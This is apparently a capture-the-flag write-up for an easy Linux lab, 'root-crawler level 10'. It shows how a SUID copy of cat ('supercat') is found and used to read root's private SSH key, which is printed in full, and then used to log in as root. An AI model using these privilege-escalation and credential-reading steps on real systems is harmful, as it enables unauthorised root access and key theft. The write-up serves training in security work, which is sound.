* **Difficulty**: Easy
* **Categories**: SSH, Weak File Permissions
* **Description**: The user can use a SUID copy of cat to read root's private SSH key and login as root.
* **Author**: malwaredetective

After logging into host and beginning your initial enumeration, you eventually discover an unknown SUID binary. 

```
hacker@root-crawler-level-10:~$ find / -perm -u=s -type f 2>/dev/null
/usr/bin/mount
/usr/bin/umount
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/sudo
/usr/local/bin/supercat
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

The binary `/usr/local/bin/supercat` is configured as an SUID binary running as root. 

```
hacker@root-crawler-level-10:~$ ls -la /usr/local/bin/supercat
-rwsr-xr-x 1 root root 39384 Jun 17 22:15 /usr/local/bin/supercat
```

Reviewing the files help menu, it does appear to be a copy of `/usr/bin/cat`:

```
hacker@root-crawler-level-10:~$ /usr/local/bin/supercat --help
Usage: /usr/local/bin/supercat [OPTION]... [FILE]...
Concatenate FILE(s) to standard output.

With no FILE, or when FILE is -, read standard input.

  -A, --show-all           equivalent to -vET
  -b, --number-nonblank    number nonempty output lines, overrides -n
  -e                       equivalent to -vE
  -E, --show-ends          display $ at end of each line
  -n, --number             number all output lines
  -s, --squeeze-blank      suppress repeated empty output lines
  -t                       equivalent to -vT
  -T, --show-tabs          display TAB characters as ^I
  -u                       (ignored)
  -v, --show-nonprinting   use ^ and M- notation, except for LFD and TAB
      --help        display this help and exit
      --version     output version information and exit

Examples:
  /usr/local/bin/supercat f - g  Output f's contents, then standard input, then g's contents.
  /usr/local/bin/supercat        Copy standard input to standard output.

GNU coreutils online help: <https://www.gnu.org/software/coreutils/>
Report any translation bugs to <https://translationproject.org/team/>
Full documentation <https://www.gnu.org/software/coreutils/cat>
or available locally via: info '(coreutils) cat invocation'
```

Exploiting these permissions, we should be able to read sensitive files owned by the root user. Perhaps we can quickly solve this challenge by simply reading root users flag?

```
hacker@root-crawler-level-10:~$ /usr/local/bin/supercat /root/root.txt
Hmm ... Isn't there normally a flag here?
```

Although we didn't find the flag, we did confirm that we had read access into the root users directory. We can start searching for other sensitive files, such as private SSH keys and eventually identify the root users private SSH key.

```
hacker@root-crawler-level-10:~$ /usr/local/bin/supercat /root/.ssh/id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAnIYLrzwVDiRfJLsfCyt5VLLtWlTPWlR1rx0OFHNwrQs1aMErp6To
WR2KLW1358ptEh8fdKLM9OSi72XNbD37sMGitrGoTvS+zf/+tuhhQW3wYW9wbYvcyLVTp/
g9hhgFC7QAFqnGOvdbEFo89oo3lyxTna1UeS51RBO6C+IePRf5ZTquAOPyBpIBhiu4ZwD2
ikwUgZKipWnTCMMTF1TfKWlIpzjmZDIz7ptKtmiWeQb1krSfhOYT+3FYhtMwdD1xiPjGPh
tDdhIkeWGFtYWoEYYChUmjG7mwizMQWORCeFKn4uqVFyzdT2D5zgUHsSEPmfj9iWLizeOg
lBeuKwQKuQAAA8gJmDfgCZg34AAAAAdzc2gtcnNhAAABAQCchguvPBUOJF8kux8LK3lUsu
1aVM9aVHWvHQ4Uc3CtCzVowSunpOhZHYotbXfnym0SHx90osz05KLvZc1sPfuwwaK2sahO
9L7N//626GFBbfBhb3Bti9zItVOn+D2GGAULtAAWqcY691sQWjz2ijeXLFOdrVR5LnVEE7
oL4h49F/llOq4A4/IGkgGGK7hnAPaKTBSBkqKladMIwxMXVN8paUinOOZkMjPum0q2aJZ5
BvWStJ+E5hP7cViG0zB0PXGI+MY+G0N2EiR5YYW1hagRhgKFSaMbubCLMxBY5EJ4Uqfi6p
UXLN1PYPnOBQexIQ+Z+P2JYuLN46CUF64rBAq5AAAAAwEAAQAAAQBBSdaI3xZnQjuffh/q
UFV5Q3Mm2TZulslJ5GQxmp92xrSd/+leMbarKVuwLDe2KyUIyIud4qR8R/xAwGWJz2bzaS
mebAdo+8S096F/GPosSRfaBJpQT2UmISCGcVD0ZIOCSLA6w9FIWlIVRZalPa0HdTlhjWGt
dHf8j//sIgL79yLhcark/4ZZVtivvNrWUFFEWhZ6C7B4NO0gir5kyxIqBSwCQPCfxRDZxV
iKP4VlZmbmHIHnOQnvJZt+cUuN2ckNW3C+aLM/DB1Chuu2x+5wG1zO/uON8XUyA8nSGunF
sCRimCRpfJMIID41axEkweuHH+2vyCczHJl9QqoG6VObAAAAgAxaFKeIddxDRW1W1UWYBM
2AlAPqictMutDUatB7Sz+lDWWFxzqnVsBVFa7451wNTXsSRglnJNZ6Rqtf1wjONbC/YdNP
a2NouAw/BkUai9egb0wLloYQNABvYq8x39Rs4ldTsITo7km3891RuutuPj3rDF2Dst5Mup
m1WE5v1iPkAAAAgQDbYNvYmHJiQDi7wRq63S1ROut3xBn+vxhHZwXniQ0gbl8T+wbAS+rC
pw2ZWLTGJ2zouA12zZRBS4uGiiZGx8cfpBMBKD5B03kW3VeL3uPQl17moKnX9/FkmlLjTF
nTHQF4/iBvghwtmGeZ47P+GlZRFL42CzQy2j/0BbJYja8gDwAAAIEAtqcWaHO4M5Wo0kJf
C4ccCN65qwsmhAhH5Yd405/8E/75MvWnU51xvfWy6jWUFth3NxRpOs1PAxi2Z7XhOECI5C
IN4gYhin6GrTZCzvbwdPbQUl6HOX24tl35s4Ew2Rt/PQl3bE3GqGAlZmYdwC9X7L/K56Kw
D8/K+1HnFdXJ4LcAAAARcm9vdEBlNzc3OWZmY2M4MDcBAg==
-----END OPENSSH PRIVATE KEY-----
```

We can now copy this key to a new file: `root.key`, update our permissions with `chmod 400 root.key` and SSH into the target as root. 

```
hacker@root-crawler-level-10:~$ ssh -i root.key root@localhost
The authenticity of host 'localhost (::1)' can't be established.
ED25519 key fingerprint is SHA256:09gXY2Q5xk8mU2Wfa3JpwBPt6q+zOSa598w3NjKXQzU.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'localhost' (ED25519) to the list of known hosts.
Welcome to Ubuntu 24.04.2 LTS (GNU/Linux 6.6.87.2-microsoft-standard-WSL2 x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.
```

```
root@root-crawler-level-10:~# id
uid=0(root) gid=0(root) groups=0(root)
```

After logging in as root, we discover that the flag was hidden in a file named `hidden-flag.txt`.

```
root@root-crawler-level-10:~# ls -l
total 8
-r-------- 1 root root 33 Jun 17 22:15 hidden-flag.txt
-r-------- 1 root root 42 Jun 17 22:15 root.txt
```






